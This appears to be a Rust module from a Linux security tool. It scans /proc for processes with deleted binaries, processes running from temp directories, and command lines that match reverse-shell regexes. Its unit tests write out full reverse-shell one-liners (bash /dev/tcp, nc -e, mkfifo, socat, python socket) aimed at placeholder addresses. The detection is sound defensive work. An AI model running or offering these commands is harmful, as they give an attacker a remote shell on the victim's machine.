//! Suspicious process detection via `/proc` (read only, no `unsafe`).

use std::fs;
use std::path::Path;
use std::sync::LazyLock;

use regex::RegexSet;
use serde::Serialize;

/// Reason a process was flagged.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ProcFlag {
    /// Binary was deleted from disk while still running (fileless malware).
    DeletedBinary,
    /// Executable lives in a world-writable staging directory.
    ExecFromTemp,
    /// Command line matches a reverse shell idiom.
    ReverseShellPattern,
}

/// One flagged process.
#[derive(Debug, Clone, Serialize)]
pub struct SuspiciousProcess {
    /// Process id.
    pub pid: u32,
    /// Resolved executable path (attacker controlled).
    pub exe: String,
    /// Command line, control characters removed, truncated (attacker controlled).
    pub cmdline: String,
    /// Why it was flagged.
    pub flags: Vec<ProcFlag>,
}

const SHELL_PATTERNS: &[&str] = &[
    r"/dev/(?:tcp|udp)/",
    r"\b(?:bash|sh|zsh|dash)\s+-i\b",
    r"\b(?:nc|ncat|netcat)\b.*\s-(?:e|c)\s",
    r"\bncat\b.*--(?:exec|sh-exec)",
    r"\bmkfifo\b",
    r"\bsocat\b.*\bexec:",
    r"\bpython\d?\b.*\bsocket\b.*\bconnect\b",
    r"\bperl\b.*\bsocket\b.*\bexec\b",
];

#[allow(clippy::expect_used)]
static SHELLS: LazyLock<RegexSet> =
    LazyLock::new(|| RegexSet::new(SHELL_PATTERNS).expect("shell patterns"));

const TEMP_PREFIXES: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/user/"];

/// Pure classification of one process. Unit testable without `/proc`.
#[must_use]
pub fn classify(exe: &str, cmdline: &str) -> Vec<ProcFlag> {
    let mut flags = Vec::new();
    if exe.ends_with(" (deleted)") {
        flags.push(ProcFlag::DeletedBinary);
    }
    if TEMP_PREFIXES.iter().any(|p| exe.starts_with(p)) {
        flags.push(ProcFlag::ExecFromTemp);
    }
    if SHELLS.is_match(cmdline) {
        flags.push(ProcFlag::ReverseShellPattern);
    }
    flags
}

fn clean(s: &str, max: usize) -> String {
    s.chars().filter(|c| !c.is_control()).take(max).collect()
}

/// Scan `proc_root` (normally `/proc`). `limit` bounds the output.
#[must_use]
pub fn scan_proc(proc_root: &Path, limit: usize) -> Vec<SuspiciousProcess> {
    let mut out = Vec::new();
    let Ok(rd) = fs::read_dir(proc_root) else {
        return out;
    };
    for entry in rd.flatten() {
        let Some(pid) = entry
            .file_name()
            .to_str()
            .and_then(|s| s.parse::<u32>().ok())
        else {
            continue;
        };
        let dir = entry.path();
        let Ok(exe_path) = fs::read_link(dir.join("exe")) else {
            continue;
        };
        let exe = exe_path.to_string_lossy().into_owned();
        let raw = fs::read(dir.join("cmdline")).unwrap_or_default();
        let cmd: String = raw
            .split(|b| *b == 0)
            .map(|p| String::from_utf8_lossy(p).into_owned())
            .collect::<Vec<_>>()
            .join(" ");
        let flags = classify(&exe, &cmd);
        if !flags.is_empty() {
            out.push(SuspiciousProcess {
                pid,
                exe: clean(&exe, 200),
                cmdline: clean(&cmd, 300),
                flags,
            });
            if out.len() >= limit.clamp(1, 200) {
                break;
            }
        }
    }
    out.sort_by_key(|p| p.pid);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn patterns_compile() {
        assert_eq!(SHELLS.len(), SHELL_PATTERNS.len());
    }

    #[test]
    fn flags_reverse_shells() {
        for c in [
            "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
            "nc -e /bin/sh 203.0.113.9 4444",
            "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 1.2.3.4 99 >/tmp/f",
            "socat tcp:1.2.3.4:99 exec:/bin/sh",
            "python3 -c import socket,os;s=socket.socket();s.connect((\"1.2.3.4\",9))",
        ] {
            assert!(
                classify("/usr/bin/x", c).contains(&ProcFlag::ReverseShellPattern),
                "{c}"
            );
        }
    }

    #[test]
    fn flags_deleted_and_temp_binaries() {
        assert!(classify("/usr/bin/miner (deleted)", "").contains(&ProcFlag::DeletedBinary));
        assert!(classify("/dev/shm/.x", "").contains(&ProcFlag::ExecFromTemp));
    }

    #[test]
    fn normal_processes_are_clean() {
        for (e, c) in [
            ("/usr/bin/bash", "bash -lc ls"),
            ("/usr/sbin/sshd", "sshd -D"),
            ("/usr/bin/python3", "python3 manage.py runserver"),
            ("/usr/bin/nc", "nc -z localhost 5432"),
        ] {
            assert!(classify(e, c).is_empty(), "{e} {c}");
        }
    }

    #[test]
    fn scan_runs_on_real_proc_without_panicking() {
        let found = scan_proc(Path::new("/proc"), 50);
        assert!(found.len() <= 50);
        assert!(scan_proc(Path::new("/definitely/not/here"), 5).is_empty());
    }
}
